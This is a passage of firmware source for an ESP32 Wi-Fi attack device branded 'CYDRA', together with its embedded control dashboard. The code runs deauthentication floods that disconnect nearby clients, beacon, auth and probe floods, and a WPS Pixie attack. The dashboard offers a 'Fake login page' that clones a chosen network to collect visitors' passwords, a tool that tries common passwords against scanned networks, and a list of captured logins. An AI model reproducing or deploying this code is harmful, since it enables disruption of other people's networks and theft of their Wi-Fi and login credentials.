        } else if (curChannel() != gHomeCh) {
          gHop = gHomeCh;
          esp_wifi_set_channel(gHomeCh, WIFI_SECOND_CHAN_NONE);
          syncHop();
        } else if (millis() - gHopAt >= 400) {
          gHopAt = millis();
          uint8_t ch = gPeekCh ? gPeekCh : gHomeCh;
          do {
            ch = (ch >= 13) ? 1 : ch + 1;
          } while (ch == gHomeCh);
          gPeekCh = ch;
          gHop = ch;
          esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
          gHopAway = true;
        }
      }
    }
  }

  if (gWpsState == WPS_RUN && millis() - gWpsAt > 60000) wpsPixieStop();

  switch (gMode) {
    case M_DEAUTH_ALL: {
      static uint32_t lastHit = 0;
      webHop(140, 40);
      bool away = apBusy() && gHopAway;
      if (millis() - lastHit > (away ? 15u : (apBusy() ? 55u : 140u))) {
        lastHit = millis();
        uint8_t live = curChannel();
        wifi_tests::ClientRef clients[24];
        int n = wifi_tests::sniffCopy(clients, 24);
        for (int i = 0; i < n; i++) {
          // Never retune from the kick loop: it would fight webHop and drop
          // an associated phone. Only kick clients on the live channel.
          if (clients[i].ch != live) continue;
          wifi_tests::ClientRef c = clients[i];
          c.ch = 0;
          wifi_tests::sendDeauth(c);
          gSent++;
        }
        // Broadcast fallback to scanned APs on the live channel: the flood
        // still evicts clients when no client MAC has been learned yet.
        static uint8_t apCursor = 0;
        int sentBc = 0;
        for (int pass = 0; pass < gScanCount && sentBc < 2; pass++) {
          int idx = (apCursor + pass) % gScanCount;
          if (gScan[idx].ch != live) continue;
          static const uint8_t zero[6] = {0};
          if (memcmp(gScan[idx].bssid, zero, 6) == 0) continue;
          wifi_tests::ClientRef bc;
          memset(bc.mac, 0xFF, 6);
          memcpy(bc.ap, gScan[idx].bssid, 6);
          bc.ch = 0;
          wifi_tests::sendDeauth(bc);
          gSent++;
          sentBc++;
          apCursor = (uint8_t)((idx + 1) % gScanCount);
        }
      }
      break;
    }
    case M_DEAUTH_AP: {
      static uint32_t last = 0;
      if (millis() - last > 110) {
        last = millis();
        wifi_tests::ClientRef clients[24];
        int n = wifi_tests::sniffCopy(clients, 24);
        for (int i = 0; i < n; i++) {
          if (clients[i].ch != gTargetCh) continue;
          wifi_tests::ClientRef c = clients[i];
          c.ch = 0;
          wifi_tests::sendDeauth(c);
          gSent++;
        }
        // Always add one broadcast deauth from the target BSSID so the target
        // drops clients even before unicast learning has seen them.
        wifi_tests::ClientRef bc;
        memset(bc.mac, 0xFF, 6);
        memcpy(bc.ap, gTarget, 6);
        bc.ch = 0;
        wifi_tests::sendDeauth(bc);
        gSent++;
      }
      break;
    }
    case M_BEACON: {
      static uint32_t last = 0, lastCh = 0;
      static uint8_t bchIdx = 0;
      static bool bInit = false;
      static const uint8_t kBCh[3] = {6, 1, 11};
      if (!apBusy()) {
        // No dashboard client: park 2.8 s on 6/1/11 like the device engine
        // so an iPhone sweep on any of those channels hears the whole set.
        if (!bInit) {
          bInit = true;
          gWasBusy = false;
          gHopAway = false;
          gHomeCh = 0;
          bchIdx = 0;
          gHop = kBCh[0];
          esp_wifi_set_channel(kBCh[0], WIFI_SECOND_CHAN_NONE);
          lastCh = millis();
        }
        if (millis() - lastCh >= 2800) {
          lastCh = millis();
          bchIdx = (uint8_t)((bchIdx + 1) % 3);
          gHop = kBCh[bchIdx];
          esp_wifi_set_channel(gHop, WIFI_SECOND_CHAN_NONE);
        }
      } else {
        bInit = false;
        // Phone on the control AP: stay on home and only peek briefly.
        webHop(700, 50);
      }
      uint32_t gap = (apBusy() && gHopAway) ? 15u : 5u;
      if (millis() - last >= gap) {
        last = millis();
        uint8_t live = curChannel();
        const char *nm = kBait[gBaitIdx % 30];
        for (int i = 0; i < 3; i++) sendBeacon(nm, live);
        gBaitIdx = (gBaitIdx + 1) % 30;
      }
      break;
    }
    case M_AUTH: {
      static uint32_t last = 0;
      if (millis() - last > 18) {
        last = millis();
        for (int i = 0; i < 4; i++) {
          sendAuthFrame();
          gSent++;
        }
      }
      break;
    }
    case M_PROBE_LOAD: {
      static uint32_t last = 0;
      if (millis() - last > 12) {
        last = millis();
        for (int i = 0; i < 5; i++) sendProbeLoadFrame();
      }
      webHop(120, 40);
      break;
    }
    case M_RECON_PROBE:
    case M_RECON_CHAN:
    case M_RECON_IDS: {
      uint32_t step = gMode == M_RECON_PROBE ? 160 : 140;
      webHop(step, 40);
      break;
    }
    default:
      break;
  }
}

// --------------------------------------------------------------------------
// dashboard page
// --------------------------------------------------------------------------
const char DASH[] PROGMEM = R"HTML(<!doctype html>
<html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#0a0e13"><meta name="color-scheme" content="dark">
<link rel="icon" href="data:,">
<title>CYDRA // CONTROL</title><style>
:root{--bg:#0a0e13;--card:#111823;--card2:#0c121a;--line:#1d2836;--line2:#2a394c;--text:#e8eef5;--muted:#8d9aab;--dim:#7d8da1;--accent:#35e07f;--accent2:#22b8cf;--warn:#ffb74a;--danger:#ff5d6c;--bd:1px solid var(--line);--bd2:1px solid var(--line2);--mono:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;--sans:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif}
*{box-sizing:border-box}
[hidden]{display:none!important}
body{margin:0;height:100vh;height:100dvh;display:flex;flex-direction:column;overflow:hidden;background:radial-gradient(900px 380px at 50% -140px,rgba(53,224,127,.1),transparent 62%),var(--bg);color:var(--text);font:14px/1.45 var(--sans)}
button,input,select{font:inherit;color:inherit;touch-action:manipulation;-webkit-tap-highlight-color:transparent}
:focus-visible{outline:2px solid var(--accent);outline-offset:2px}
.wrap{width:100%;max-width:760px;margin:0 auto;padding:0 calc(14px + env(safe-area-inset-right)) 0 calc(14px + env(safe-area-inset-left))}
header,nav{flex:none;z-index:30;background:#0b1017}
header{border-bottom:var(--bd);padding-top:env(safe-area-inset-top)}
nav{border-top:var(--bd);padding-bottom:env(safe-area-inset-bottom)}
.top{display:flex;align-items:center;gap:8px;padding:6px 0 0}
.brand{display:flex;align-items:center;gap:8px;min-width:0;flex:1}
.mark{flex:none;width:28px;height:28px;border-radius:8px;background:linear-gradient(135deg,var(--accent),var(--accent2));display:grid;place-items:center}
.mark svg{width:17px;height:17px;display:block}
.brand b{font:800 15px/1 var(--sans);white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.tools{display:flex;align-items:center;gap:6px;flex:none}
.chip,.pill{display:inline-flex;align-items:center;gap:5px;border-radius:999px;border:var(--bd2);background:var(--card2);white-space:nowrap}
.chip{min-height:44px;padding:0 10px;color:var(--muted);font:700 10.5px/1 var(--mono);cursor:pointer}
.chip b{color:var(--warn)}
.chip.ok b{color:var(--accent)}
.pill{padding:5px 8px;font:700 10px/1 var(--mono);color:var(--muted)}
.pill:before{content:"";width:6px;height:6px;border-radius:50%;background:var(--dim)}
.pill.on{color:#a8ffcb;border-color:rgba(53,224,127,.4)}
.pill.on:before{background:var(--accent);box-shadow:0 0 7px var(--accent)}
.pill.off{color:#ffc2c8;border-color:rgba(255,93,108,.35)}
.pill.off:before{background:var(--danger)}
.strip{display:flex;align-items:center;gap:10px;padding:3px 0 7px;font:600 10.5px/1.2 var(--mono);color:var(--dim);white-space:nowrap;overflow:hidden}
.strip b{color:var(--muted)}
.st-mode{flex:1;min-width:0;overflow:hidden;text-overflow:ellipsis}
#mode{color:var(--accent)}
.banner{flex:none;background:rgba(255,183,74,.11);border-bottom:1px solid rgba(255,183,74,.35);color:#ffe0ad}
.bin{display:flex;align-items:center;gap:8px;padding:5px 0}
.bd{flex:none;width:8px;height:8px;border-radius:50%;background:var(--warn);animation:pulse 1.5s infinite}
#bTxt{flex:1;min-width:0;font:700 12.5px/1.3 var(--sans);overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.banner .btn{flex:none;padding:0 16px}
main{flex:1;overflow-y:auto}
.mwrap{padding:14px 0 28px}
section[data-tab],div[data-tool]{display:flex;flex-direction:column;gap:11px}
.list,#netWrap{display:flex;flex-direction:column;gap:8px}
h2{margin:0;font:800 21px/1.2 var(--sans)}
.hint{margin:0;color:var(--muted);font-size:13.5px;line-height:1.5}
.fine{margin:0;color:var(--dim);font-size:12px;line-height:1.45}
.fine b{color:var(--muted)}
.muted{color:var(--muted);font-size:13px}
.k{display:block;font:700 11px/1.3 var(--mono);color:var(--dim);letter-spacing:.8px;text-transform:uppercase}
.krow{display:flex;align-items:center;justify-content:space-between;gap:8px;min-height:24px}
.krow .k{flex:1;min-width:0}
.krow .v{flex:none;font:700 12px/1.2 var(--mono);color:var(--warn)}
.note{margin:0;padding:9px 11px;border-radius:10px;border:1px solid rgba(255,183,74,.35);background:rgba(255,183,74,.08);color:#ffe0ad;font-size:12.5px;line-height:1.45}
.status{display:flex;align-items:center;gap:8px;min-height:20px;font-size:13px;color:var(--muted)}
#msg{min-width:0;overflow-wrap:anywhere}
.dot{flex:none;width:8px;height:8px;border-radius:50%;background:var(--dim)}
.dot.active{background:var(--accent);animation:pulse 1.6s infinite}
@keyframes pulse{50%{opacity:.35}}
@keyframes spin{to{transform:rotate(360deg)}}
.btn{display:inline-flex;align-items:center;justify-content:center;min-height:44px;padding:7px 12px;border-radius:12px;border:var(--bd2);background:var(--card2);color:var(--text);font:700 14px/1.2 var(--sans);text-align:center;text-decoration:none;cursor:pointer}
.btn.full{width:100%}
.btn.sm{padding:5px 12px;font-size:13px}
.btn.big{min-height:52px;font-size:15px}
.btn.xl{min-height:56px;font-size:16px}
.btn.primary{background:rgba(53,224,127,.16);border-color:rgba(53,224,127,.5);color:#c9ffe0}
.btn.warn{background:rgba(255,183,74,.13);border-color:rgba(255,183,74,.46);color:#ffe0ad}
.btn.danger{background:rgba(255,93,108,.15);border-color:rgba(255,93,108,.5);color:#ffc7cd}
.btn.ghost{background:none;color:var(--muted)}
.btn.busy{position:relative;color:transparent!important;pointer-events:none}
.btn.busy:after{content:"";position:absolute;width:16px;height:16px;border-radius:50%;border:2px solid rgba(232,238,245,.25);border-top-color:#e8eef5;animation:spin .7s linear infinite}
.card{background:var(--card);border:var(--bd);border-radius:14px}
.card.rows{padding:2px 12px}
.row{display:flex;align-items:center;justify-content:space-between;gap:10px;font-size:13px;color:var(--muted);min-height:36px}
.card .row{min-height:46px;padding:6px 0;border-bottom:var(--bd)}
.card .row:last-child{border-bottom:0}
.row .v{font:700 12.5px/1.3 var(--mono);color:var(--text);text-align:right;overflow-wrap:anywhere}
.row .v.hot{color:var(--accent)}
.rv{display:flex;align-items:center;gap:8px;min-width:0}
.sel{padding:14px;display:flex;flex-direction:column;gap:10px;border-color:rgba(53,224,127,.5);background:rgba(53,224,127,.07)}
.sel-name{font-size:18px;font-weight:800;line-height:1.25;overflow-wrap:anywhere}
.meta{display:flex;flex-wrap:wrap;gap:5px}
.badge{padding:2px 7px;border-radius:6px;background:#16202c;border:var(--bd);font:600 10.5px/1.4 var(--mono);color:var(--muted);white-space:nowrap}
.badge.open{color:#ffd79a;border-color:rgba(255,183,74,.4)}
.net{display:flex;align-items:center;justify-content:space-between;gap:10px;width:100%;min-height:58px;padding:10px 12px;border-radius:12px;border:var(--bd);background:var(--card2);text-align:left;cursor:pointer}
.nb{min-width:0;flex:1}
.nname{display:block;font-weight:700;font-size:14px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.nmeta{display:block;margin-top:3px;font:600 11px/1.3 var(--mono);color:var(--muted);overflow-wrap:anywhere}
.net .tick{flex:none;width:22px;height:22px;border-radius:50%;border:2px solid var(--line2);display:grid;place-items:center;font-size:12px;font-weight:800;color:transparent}
.net.sel{border-color:rgba(53,224,127,.6);background:rgba(53,224,127,.08)}
.net.sel .tick{border-color:var(--accent);background:var(--accent);color:#04140c}
.rc,.mrow,.lrow{display:flex;align-items:center;gap:10px;text-align:left}
.rc,.mrow{width:100%;padding:10px 12px;border-radius:12px;border:var(--bd);background:var(--card2)}
.rc .tx,.mrow .tx,.lrow .tx{flex:1;min-width:0}
.rc b,.mrow b,.lrow b{display:block;font-size:14.5px;font-weight:700}
.rc p,.mrow p,.lrow p{margin:3px 0 0;font-size:12.5px;line-height:1.45;color:var(--muted)}
.rc .btn{flex:none}
.rc.on{border-color:rgba(255,183,74,.5);background:rgba(255,183,74,.07)}
.mrow{min-height:64px;cursor:pointer}
.ms{flex:none;max-width:98px;font:700 10.5px/1.25 var(--mono);color:var(--warn);text-align:right}
.chev{flex:none;color:var(--dim);font-size:20px;line-height:1}
.back{align-self:flex-start;min-height:44px;padding:0 14px 0 0;border:0;background:none;color:var(--muted);font:700 13.5px/1 var(--sans);cursor:pointer}
.lcard{padding:2px 12px}
.lrow{width:100%;min-height:60px;padding:10px 0;border:0;background:none;cursor:pointer}
.lrow+.lrow{border-top:var(--bd)}
.radio{flex:none;width:20px;height:20px;border-radius:50%;border:2px solid var(--line2);display:grid;place-items:center}
.radio:after{content:"";width:10px;height:10px;border-radius:50%}
.lrow.on .radio{border-color:var(--accent)}
.lrow.on .radio:after{background:var(--accent)}
.lrow:disabled,.btn:disabled{opacity:.45;pointer-events:none}
.pnet{padding:12px;display:flex;flex-direction:column;gap:8px}
select{width:100%;min-height:48px;padding:10px 12px;border-radius:12px;border:var(--bd2);background:var(--card2);font:600 16px/1.2 var(--sans)}
select:focus{border-color:var(--accent);outline:none}
.grid2{display:grid;grid-template-columns:repeat(2,minmax(0,1fr));gap:8px}
.hrow{display:flex;gap:8px}
.hrow .btn{flex:1}
.item{display:flex;align-items:center;gap:8px;padding:10px 12px;border:var(--bd);border-radius:12px;background:var(--card2);min-width:0}
button.item{width:100%;text-align:left;cursor:pointer;min-height:48px}
.grow{flex:1;min-width:0}
.title{display:block;font-weight:700;font-size:13.5px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.sdf .title{white-space:normal;overflow-wrap:anywhere}
.pw{font:600 12.5px/1.4 var(--mono);color:#9fe8bd;margin-top:3px;word-break:break-all}
.mono{font-family:var(--mono)}
.empty{color:var(--dim);font-size:12.5px;padding:2px 0}
.empty.err{color:#ffb3ba}
.empty:empty,.fine:empty,pre:empty{display:none}
.loading{display:flex;align-items:center;gap:8px;color:var(--muted);font-size:12.5px}
.spin{display:inline-block;flex:none;width:14px;height:14px;border-radius:50%;border:2px solid rgba(232,238,245,.2);border-top-color:var(--accent);animation:spin .7s linear infinite}
.crumbs{display:flex;flex-wrap:wrap;align-items:center;min-width:0;flex:1}
.crumb,.cnow{padding:0 4px;font:700 12px/1.2 var(--sans);overflow-wrap:anywhere}
.crumb{min-height:44px;max-width:100%;border:0;background:none;color:var(--accent);text-align:left;cursor:pointer}
.csep{color:var(--dim);font-size:12px}
pre{margin:0;padding:10px;border-radius:10px;background:#080c11;border:var(--bd);color:#a8e8c0;font:11.5px/1.5 var(--mono);white-space:pre-wrap;word-break:break-word;max-height:190px;overflow:auto}
#bars{display:grid;grid-template-columns:repeat(13,minmax(0,1fr));gap:3px;height:112px;padding:9px 8px 7px;border-radius:12px;background:#080c11;border:var(--bd)}
.bar{display:flex;flex-direction:column;align-items:center;gap:3px;height:100%;min-width:0}
.bar .track{flex:1;width:100%;display:flex;align-items:flex-end}
.bar i{display:block;width:100%;min-height:3px;border-radius:3px 3px 0 0;background:#1e4a37}
.bar i.hot{background:var(--accent)}
.bar span{font:10px/1 var(--mono);color:var(--dim)}
#snk{width:100%;height:auto;aspect-ratio:5/3;display:block;border-radius:12px;border:var(--bd);background:#070b10;image-rendering:pixelated;touch-action:none}
.pad{display:grid;grid-template-columns:repeat(3,minmax(0,1fr));gap:8px;max-width:330px;margin:0 auto;width:100%}
.pad .btn{padding:9px 0;min-height:46px;font-size:16px}
.stats{display:grid;grid-template-columns:repeat(3,minmax(0,1fr));gap:6px}
.stats>div{background:var(--card2);border:var(--bd);border-radius:10px;padding:8px 9px;min-width:0}
.stats span{display:block;font:700 9.5px/1.25 var(--mono);color:var(--dim);letter-spacing:.6px;text-transform:uppercase;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.stats b{display:block;margin-top:3px;font:700 15px/1.2 var(--mono);color:var(--warn);overflow-wrap:anywhere}
.br{padding:10px 12px;display:flex;flex-direction:column;gap:8px}
#br{width:100%;height:44px;margin:0;accent-color:var(--accent);background:transparent}
.tabs{display:flex;gap:2px}
.tabs button{flex:1;min-width:0;min-height:56px;padding:4px 2px;border:0;border-top:2px solid transparent;background:none;color:var(--muted);font:700 12px/1.2 var(--sans);cursor:pointer}
.tabs button.on{color:var(--accent);border-top-color:var(--accent)}
.toast{position:fixed;left:50%;bottom:calc(70px + env(safe-area-inset-bottom));z-index:70;max-width:calc(100vw - 28px);padding:10px 14px;border-radius:10px;border:var(--bd2);background:#182130;font-size:13px;font-weight:600;box-shadow:0 8px 28px rgba(0,0,0,.55);opacity:0;transform:translateX(-50%);pointer-events:none;text-align:center}
.toast.show{opacity:1}
.toast.ok{border-color:rgba(53,224,127,.5);color:#b9ffd6}
.toast.err{border-color:rgba(255,93,108,.55);color:#ffd0d5}
.modal{position:fixed;inset:0;z-index:60;display:flex;justify-content:center;padding:16px;padding-bottom:calc(16px + env(safe-area-inset-bottom));overflow-y:auto;-webkit-overflow-scrolling:touch;background:rgba(4,7,10,.78)}
.sheet{width:100%;max-width:380px;max-height:calc(100vh - 32px);max-height:calc(100dvh - 32px);overflow-y:auto;-webkit-overflow-scrolling:touch;background:#121923;border:var(--bd2);border-radius:16px;padding:18px;margin:auto}
.sheet h2{font-size:18px;margin:0 0 6px}
.sheet .hint{margin-bottom:12px}
.sheet input{width:100%;min-height:48px;padding:11px 13px;border-radius:10px;border:var(--bd2);background:#0b1017;font:700 19px/1.2 var(--mono);letter-spacing:5px;outline:none;margin-bottom:10px}
.sheet input:focus{border-color:var(--accent)}
#passInput{letter-spacing:normal;font-size:16px;font-weight:600}
.err{color:#ffb3ba;background:rgba(255,93,108,.12);border:1px solid rgba(255,93,108,.35);border-radius:8px;padding:8px 10px;font-size:12px;margin-bottom:10px;line-height:1.45}
@media(max-width:360px){.brand b{font-size:14px;letter-spacing:.3px}.chip{padding:0 8px}.strip{gap:8px}}
@media(max-width:339px){.rc{flex-wrap:wrap}.rc .btn{flex:1 1 100%}.pr{display:none}.stats{grid-template-columns:repeat(2,minmax(0,1fr))}}
@media(prefers-reduced-motion:reduce){.dot.active,.bd,.spin,.btn.busy:after{animation:none}}
</style></head><body>
<header><div class="wrap">
<div class="top">
<div class="brand"><span class="mark"><svg viewBox="0 0 24 24" fill="none" stroke="#04140c" stroke-width="2.4" stroke-linecap="round"><path d="M3 9.2C8 5.2 16 5.2 21 9.2M6.4 12.8c3.2-2.6 8-2.6 11.2 0M9.6 16.4c1.4-1.1 3.4-1.1 4.8 0"/></svg></span><b>CYDRA</b></div>
<div class="tools"><button id="pairBtn" class="chip" onclick="openPair(null)"><span>Pair</span><b id="pairCode">-</b></button><span id="link" class="pill off">Connecting</span></div>
</div>
<div class="strip"><span class="st-mode"><b id="mode">Idle</b></span><span>CH <b id="ch">-</b></span><span><b id="frames">0</b> fr</span><span class="pr"><b id="probes">0</b> pr</span></div>
</div></header>
<div id="banner" class="banner" role="status" hidden><div class="wrap bin"><span class="bd"></span><span id="bTxt"></span><button id="stopBtn" class="btn danger sm" onclick="stopNow(this)">Stop</button></div></div>
<main id="main"><div class="wrap mwrap">
<section data-tab="scan">
<h2>Find Wi-Fi networks</h2>
<p class="hint">Scan, pick a network, then act on it.</p>
<button id="scanBtn" class="btn primary xl full" onclick="scan(this)">Scan Wi-Fi</button>
<p class="fine">Scanning stops any running test.</p>
<p class="fine">ESP32 radio scans 2.4 GHz only &mdash; a dual-band 5 GHz SSID appears here via its 2.4 GHz radio.</p>
<div class="status"><span id="liveDot" class="dot"></span><span id="msg" aria-live="polite">Connecting...</span></div>
<div id="scanState" class="empty"></div>
<div id="selCard" class="card sel" hidden>
<div class="k">Selected network</div>
<div class="sel-name" id="selName"></div>
<div class="meta" id="selMeta"></div>
<button id="btnFake" class="btn warn big full" onclick="gotoPortal()">Fake login page</button>
<button id="btnKick" class="btn danger big full" onclick="kickSel(this)">Kick devices</button>
<p id="selHint" class="fine" hidden>Hidden networks can't be cloned.</p>
</div>
<div id="netWrap" hidden>
<div class="krow"><span class="k">Networks</span><span class="k" id="netCount"></span></div>
<div id="nets" class="list"></div>
</div>
</section>
<section data-tab="attack" hidden>
<h2>Radio tests</h2>
<p class="hint">One test runs at a time. Starting a new one stops the old one.</p>
<p id="atkNote" class="note" hidden>Fake login page is running. Stop it in Portal before starting a radio test.</p>
<div class="list">
<div class="rc" data-atk="deauth"><div class="tx"><b>Kick all devices</b><p>Disconnects everyone on all channels 1-13.</p></div><button class="btn sm danger" onclick="atk('deauth',this)">Start</button></div>
<div class="rc" data-atk="auth"><div class="tx"><b>Auth flood</b><p>Many login requests to nearby access points. Rarely kicks anyone.</p></div><button class="btn sm primary" onclick="atk('auth',this)">Start</button></div>
<div class="rc" data-atk="probe"><div class="tx"><b>Probe flood</b><p>Broadcasts fake network searches to nearby devices.</p></div><button class="btn sm primary" onclick="atk('probe',this)">Start</button></div>
<div class="rc" data-atk="beacon"><div class="tx"><b>Fake Wi-Fi names</b><p>Broadcasts bait network names on your channel. Doesn't disconnect anyone.</p></div><button class="btn sm warn" onclick="atk('beacon',this)">Start</button></div>
</div>
</section>
<section data-tab="portal" hidden>
<h2>Fake login page</h2>
<p class="hint">Copies a network and serves a fake login page to anyone who joins.</p>
<div class="k">Network</div>
<div class="card pnet">
<div id="portalEmpty" class="krow"><span class="muted">No network selected</span><button class="btn ghost sm" onclick="showTab('scan')">Pick a network</button></div>
<div id="portalTarget" hidden><div class="sel-name" id="portalName"></div><div class="meta" id="portalMeta"></div></div>
</div>
<label class="k" for="twin">Page style</label>
<select id="twin" onchange="syncPortalKey()"><option value="0">Open full clone (exact name + BSSID)</option><option value="2">Open clone (name + _Guest)</option><option value="1">Open clone (zero-width copy)</option><option value="3">Open clone (own BSSID)</option><option value="4">WPA2 exact clone (saved or typed key; OPEN fallback)</option></select>
<div id="portalKeyWrap" hidden><label class="k" for="portalKey" style="margin-bottom:6px">WPA2 passphrase (optional if saved)</label><input id="portalKey" class="inp" type="password" maxlength="63" placeholder="8-63 chars for target network" autocomplete="off" autocapitalize="off" autocorrect="off" spellcheck="false"></div>
<button id="portalBtn" class="btn warn big full" onclick="portalMain(this)">Start fake login page</button>
<p class="fine">Your phone moves to the fake network. Rejoin the clone and open <b>192.168.4.1:8080</b> to return.</p>
<div class="krow"><span class="k">Visitors (<span id="vCount">0</span>)</span></div>
<div id="devs" class="list"><div class="empty">No visitors yet</div></div>
<div class="krow"><span class="k">Captured logins (<span id="credCount">0</span>)</span></div>
<div class="grid2"><button class="btn ghost" onclick="loadCreds(this)">Show</button><button class="btn danger" onclick="clearCreds(this)">Clear all</button></div>
<div id="credList" class="list"><div class="empty">Nothing captured yet. Logins from the portal and Password test appear here.</div></div>
</section>
<section data-tab="tools" hidden>
<div data-tool="menu">
<h2>Tools</h2>
<div class="list">
<button class="mrow" onclick="showTool('pt')"><span class="tx"><b>Password test</b><p>Try common passwords on your scan.</p></span><span class="ms" id="mPt"></span><span class="chev">&rsaquo;</span></button>
<button class="mrow" onclick="showTool('wps')"><span class="tx"><b>WPS test</b><p>Scan for WPS and try a handshake.</p></span><span class="ms" id="mWps"></span><span class="chev">&rsaquo;</span></button>
<button class="mrow" onclick="showTool('listen')"><span class="tx"><b>Listen</b><p>Probe sniff, channel map, deauth watch.</p></span><span class="ms" id="mListen"></span><span class="chev">&rsaquo;</span></button>
<button class="mrow" onclick="showTool('sd')"><span class="tx"><b>SD card</b><p>Browse card files, save session marker.</p></span><span class="chev">&rsaquo;</span></button>
<button class="mrow" onclick="showTool('fun')"><span class="tx"><b>Fun</b><p>Snake and screen effects.</p></span><span class="chev">&rsaquo;</span></button>
</div>
</div>
<div data-tool="pt" hidden>
<button class="back" onclick="showTool('menu')">&lsaquo; Tools</button>
<h2>Password test</h2>
<p class="hint">Tries 12 common passwords on each network from your scan. Secured ones take up to 6.5 s each.</p>
<p id="ptNote" class="note" hidden>Fake login page is running. Stop it in Portal before starting a password test.</p>
<button id="ptStart" class="btn primary big full" onclick="go('/api/passtest?run=1',0,this)">Start password test</button>
<button class="btn ghost full" onclick="go('/api/passtest?clear=1',0,this)">Reset</button>
<div class="row"><span>Status</span><span class="v" id="ptN">Not running</span></div>
<pre id="ptlog" aria-label="Password test log"></pre>
</div>
<div data-tool="wps" hidden>
<button class="back" onclick="showTool('menu')">&lsaquo; Tools</button>
<h2>WPS test</h2>
<p class="hint">Scans for WPS networks, then tries a handshake on the one you pick. The radio leaves this channel up to 60 s.</p>
<p id="wpsNote" class="note" hidden>Fake login page is running. Stop it in Portal before using WPS.</p>
<div class="hrow"><button id="wpsScan" class="btn primary" onclick="go('/api/wps?scan=1',0,this)">Scan for WPS</button><button id="wpsStop" class="btn danger" onclick="go('/api/wps?stop=1',0,this)" hidden>Stop WPS</button></div>
<div class="row"><span>Status</span><span class="v" id="wpsst">Not running</span></div>
<div id="wps" class="list"></div>
<pre id="wpslog" aria-label="WPS log"></pre>
</div>
<div data-tool="listen" hidden>
<button class="back" onclick="showTool('menu')">&lsaquo; Tools</button>
<h2>Listen</h2>
<p class="hint">Passive listeners. They only count, they never disconnect anyone.</p>
<div class="card lcard">
<button class="lrow" data-rc="probe" onclick="go('/api/recon?m=probe',1,this)"><span class="radio"></span><span class="tx"><b>Probe sniff</b><p>Counts network names devices are searching for</p></span></button>
<button class="lrow" data-rc="chan" onclick="go('/api/recon?m=chan',1,this)"><span class="radio"></span><span class="tx"><b>Channel map</b><p>Shows Wi-Fi traffic on channels 1-13</p></span></button>
<button class="lrow" data-rc="ids" onclick="go('/api/recon?m=ids',1,this)"><span class="radio"></span><span class="tx"><b>Deauth watch</b><p>Counts deauth attacks around you</p></span></button>
</div>
<div class="k">Frames per channel (1-13)</div>
<div id="bars" aria-label="Frames per channel"></div>
</div>
<div data-tool="sd" hidden>
<button class="back" onclick="showTool('menu')">&lsaquo; Tools</button>
<h2>SD card</h2>
<p class="hint">Browse the card. Save session marker appends a line to <b>/cyd-log.txt</b>. Passwords never go to the card.</p>
<div class="grid2"><button id="sdRead" class="btn primary" onclick="sdLoad(sdPath,this)">Read SD card</button><button class="btn ghost" onclick="saveLogs(this)">Save session marker</button></div>
<div id="sdMsg" class="fine"></div>
<div class="krow"><div id="sdCrumb" class="crumbs"><span class="cnow">SD card</span></div><button id="sdUp" class="btn ghost sm" onclick="sdUp(this)" disabled>Up</button></div>
<div id="sdf" class="list"><div class="empty">Tap Read SD card to list files.</div></div>
<a id="sdDl" class="btn ghost sm" href="#" download hidden>Download file</a>
<pre id="sdView" aria-label="File preview"></pre>
</div>
<div data-tool="fun" hidden>
<button class="back" onclick="showTool('menu')">&lsaquo; Tools</button>
<h2>Fun</h2>
<p class="hint">Swipe the board or use the arrows. Screen effects draw on the device's own screen.</p>
<canvas id="snk" width="300" height="180" aria-label="Snake game"></canvas>
<div class="pad">
<span></span><button class="btn ghost" aria-label="Up" onclick="dir(3)">&#9650;</button><span></span>
<button class="btn ghost" aria-label="Left" onclick="dir(1)">&#9664;</button><button class="btn primary" onclick="snakeStart()">Start</button><button class="btn ghost" aria-label="Right" onclick="dir(0)">&#9654;</button>
<span></span><button class="btn ghost" aria-label="Down" onclick="dir(2)">&#9660;</button><span></span>
</div>
<div class="row"><span>Score</span><span class="v" id="snks">0</span></div>
<div class="krow"><span class="k">Screen effects</span><span class="v" id="fxN">Off</span></div>
<div class="grid2">
<button class="btn primary" onclick="go('/api/fun?m=globe',1,this)">Globe</button>
<button class="btn primary" onclick="go('/api/fun?m=radar',1,this)">Radar</button>
<button class="btn ghost" onclick="go('/api/fun?m=color',1,this)">Colour wash</button>
<button class="btn danger" onclick="go('/api/fun?m=off',1,this)">Stop effects</button>
</div>
</div>
</section>
<section data-tab="device" hidden>
<h2>Device</h2>
<div class="k">Hotspot</div>
<div class="card rows">
<div class="row"><span>Network name</span><b class="v">CYDRA-CONTROL</b></div>
<div class="row"><span>Password</span><b class="v" id="pw">-</b></div>
<div class="row"><span>Pair code</span><span class="rv"><b class="v" id="dPair">Not paired</b><button class="btn ghost sm" onclick="openPair(null)">Change</button></span></div>
<div class="row"><span>Firmware</span><b class="v" id="ver">-</b></div>
<div class="row"><span>Uptime</span><b class="v" id="hup">-</b></div>
</div>
<button class="btn ghost full" onclick="setPass(this)">Change hotspot password</button>
<p class="fine">8-10 chars, no spaces. Applies after restart.</p>
<div class="k">Live counters</div>
<div class="stats">
<div><span>Sent</span><b id="dSent">0</b></div>
<div><span>Probes</span><b id="dProbes">0</b></div>
<div><span>Portal hits</span><b id="hits">0</b></div>
<div><span>Deauth</span><b id="dfr">0</b></div>
<div><span>Disassoc</span><b id="dsc">0</b></div>
</div>
<div class="krow"><label class="k" for="br">Screen brightness</label><span class="v" id="brVal">140</span></div>
<div class="card br">
<input id="br" type="range" min="24" max="255" step="1" value="140" aria-label="Screen brightness">
</div>
<p class="fine">Last brightness set from this browser: <b id="brLast">-</b></p>
<button class="btn danger big full" onclick="reboot()">Restart device</button>
<p class="fine">Restart drops the hotspot for a few seconds.</p>
</section>
</div></main>
<nav id="tabs" aria-label="Sections"><div class="wrap tabs">
<button data-go="scan" class="on" aria-current="page" onclick="showTab('scan')">Scan</button>
<button data-go="attack" onclick="showTab('attack')">Attack</button>
<button data-go="portal" onclick="showTab('portal')">Portal</button>
<button data-go="tools" onclick="showTab('tools')">Tools</button>
<button data-go="device" onclick="showTab('device')">Device</button>
</div></nav>
<div id="toast" class="toast" role="status" aria-live="polite"></div>
